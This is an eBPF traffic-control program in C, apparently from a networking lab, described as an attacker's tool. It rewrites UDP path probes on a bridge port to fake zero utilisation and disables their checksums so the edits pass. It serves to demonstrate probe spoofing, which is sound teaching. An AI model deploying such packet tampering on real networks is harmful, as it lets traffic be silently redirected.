// The attacker's program. It is attached to the bridge port in m that leads to s1, so it sees
// every packet that s3 sends to s1. For each path probe (UDP to port 9000 starting with "PP"),
// it overwrites the utilisation field with 0, so s3's path looks idle. It also sets the UDP
// checksum to 0, which in IPv4 means "no checksum", so that the edited packet is not thrown
// away by s1's kernel as corrupt. A checksum detects accidents, not attackers, because anyone
// who changes a packet can compute a new one.
#include <linux/bpf.h>
#include <linux/pkt_cls.h>
#include <linux/if_ether.h>
#include <linux/in.h>
#include <linux/ip.h>
#include <linux/udp.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_endian.h>

#define PROBE_PORT 9000
#define UTIL_OFF 8       // the utilisation field's offset inside the UDP payload

SEC("tc_tamper")
int tamper(struct __sk_buff *skb)
{
    void *data = (void *)(long)skb->data;
    void *end = (void *)(long)skb->data_end;
    struct ethhdr *eth = data;
    if ((void *)(eth + 1) > end || eth->h_proto != bpf_htons(ETH_P_IP))
        return TC_ACT_OK;
    struct iphdr *ip = (void *)(eth + 1);
    if ((void *)(ip + 1) > end || ip->protocol != IPPROTO_UDP || ip->ihl != 5)
        return TC_ACT_OK;
    struct udphdr *udp = (void *)(ip + 1);
    if ((void *)(udp + 1) > end || udp->dest != bpf_htons(PROBE_PORT))
        return TC_ACT_OK;
    unsigned char *pl = (void *)(udp + 1);
    if ((void *)(pl + UTIL_OFF + 4) > end || pl[0] != 'P' || pl[1] != 'P')
        return TC_ACT_OK;
    __u32 zero = 0;
    __u16 nocsum = 0;
    int base = sizeof(*eth) + sizeof(*ip);
    bpf_skb_store_bytes(skb, base + sizeof(*udp) + UTIL_OFF, &zero, 4, 0);
    bpf_skb_store_bytes(skb, base + 6, &nocsum, 2, 0);
    return TC_ACT_OK;
}

char LICENSE[] SEC("license") = "GPL";
